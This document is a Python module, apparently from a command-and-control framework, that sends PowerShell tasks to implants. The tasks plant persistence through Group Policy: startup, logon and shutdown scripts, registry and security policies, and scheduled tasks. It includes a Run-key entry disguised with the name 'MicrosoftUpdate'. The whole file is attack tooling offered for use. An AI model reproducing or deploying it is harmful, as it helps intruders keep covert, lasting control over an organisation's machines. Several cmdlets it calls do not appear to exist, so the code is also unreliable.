"""
GPO Persistence — Group Policy-based persistence
"""

import time
from typing import Dict, List, Optional, Any

import sys
import os
sys.path.append(os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))))

from core.server import manager, db


class GPOPersistence:
    """
    GPO persistence module
    
    Methods:
    - Startup scripts
    - Shutdown scripts
    - Logon scripts
    - Logoff scripts
    - Registry policies
    - Security policies
    """
    
    @staticmethod
    def add_startup_script(implant_id: str, gpo_name: str, script_path: str) -> Optional[int]:
        """
        Add startup script to GPO
        
        Args:
            implant_id: Beacon ID
            gpo_name: GPO name
            script_path: Script path
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'powershell -command "Set-GPStartupScript -Name \'{gpo_name}\' -Script \'{script_path}\'"'
        )
    
    @staticmethod
    def add_shutdown_script(implant_id: str, gpo_name: str, script_path: str) -> Optional[int]:
        """
        Add shutdown script to GPO
        
        Args:
            implant_id: Beacon ID
            gpo_name: GPO name
            script_path: Script path
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'powershell -command "Set-GPShutdownScript -Name \'{gpo_name}\' -Script \'{script_path}\'"'
        )
    
    @staticmethod
    def add_logon_script(implant_id: str, gpo_name: str, script_path: str) -> Optional[int]:
        """
        Add logon script to GPO
        
        Args:
            implant_id: Beacon ID
            gpo_name: GPO name
            script_path: Script path
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'powershell -command "Set-GPLogonScript -Name \'{gpo_name}\' -Script \'{script_path}\'"'
        )
    
    @staticmethod
    def add_logoff_script(implant_id: str, gpo_name: str, script_path: str) -> Optional[int]:
        """
        Add logoff script to GPO
        
        Args:
            implant_id: Beacon ID
            gpo_name: GPO name
            script_path: Script path
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'powershell -command "Set-GPLogoffScript -Name \'{gpo_name}\' -Script \'{script_path}\'"'
        )
    
    @staticmethod
    def add_registry_policy(implant_id: str, gpo_name: str, key_path: str,
                            value_name: str, value_data: str, value_type: str = "REG_SZ") -> Optional[int]:
        """
        Add registry policy to GPO
        
        Args:
            implant_id: Beacon ID
            gpo_name: GPO name
            key_path: Registry key path
            value_name: Value name
            value_data: Value data
            value_type: Value type
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'powershell -command "Set-GPRegistryValue -Name \'{gpo_name}\' -Key \'{key_path}\' -ValueName \'{value_name}\' -Type {value_type} -Value \'{value_data}\'"'
        )
    
    @staticmethod
    def add_security_policy(implant_id: str, gpo_name: str, policy_name: str,
                            policy_value: str) -> Optional[int]:
        """
        Add security policy to GPO
        
        Args:
            implant_id: Beacon ID
            gpo_name: GPO name
            policy_name: Policy name
            policy_value: Policy value
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'powershell -command "Set-GPSecurityPolicy -Name \'{gpo_name}\' -Policy \'{policy_name}\' -Value \'{policy_value}\'"'
        )
    
    @staticmethod
    def add_scheduled_task_policy(implant_id: str, gpo_name: str, task_name: str,
                                  command: str, schedule: str = "onlogon") -> Optional[int]:
        """
        Add scheduled task policy to GPO
        
        Args:
            implant_id: Beacon ID
            gpo_name: GPO name
            task_name: Task name
            command: Command to execute
            schedule: Schedule
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'powershell -command "Set-GPScheduledTask -Name \'{gpo_name}\' -TaskName \'{task_name}\' -Command \'{command}\' -Schedule \'{schedule}\'"'
        )
    
    @staticmethod
    def create_gpo_with_persistence(implant_id: str, gpo_name: str, script_path: str,
                                    target_ou: str = "") -> Dict[str, Optional[int]]:
        """
        Create GPO with multiple persistence scripts
        
        Args:
            implant_id: Beacon ID
            gpo_name: GPO name
            script_path: Script path
            target_ou: Target OU
            
        Returns:
            Dictionary of task IDs
        """
        results = {}
        results["startup"] = GPOPersistence.add_startup_script(implant_id, gpo_name, script_path)
        results["logon"] = GPOPersistence.add_logon_script(implant_id, gpo_name, script_path)
        results["shutdown"] = GPOPersistence.add_shutdown_script(implant_id, gpo_name, script_path)
        
        # Add registry persistence
        results["registry"] = GPOPersistence.add_registry_policy(
            implant_id, gpo_name,
            "HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
            "MicrosoftUpdate", script_path
        )
        
        return results
    
    @staticmethod
    def list_gpos(implant_id: str) -> Optional[int]:
        """
        List GPOs
        
        Args:
            implant_id: Beacon ID
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            'powershell -command "Get-GPO"'
        )
    
    @staticmethod
    def remove_gpo(implant_id: str, gpo_name: str) -> Optional[int]:
        """
        Remove GPO
        
        Args:
            implant_id: Beacon ID
            gpo_name: GPO name
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'powershell -command "Remove-GPO -Name \'{gpo_name}\' -Force"'
        )
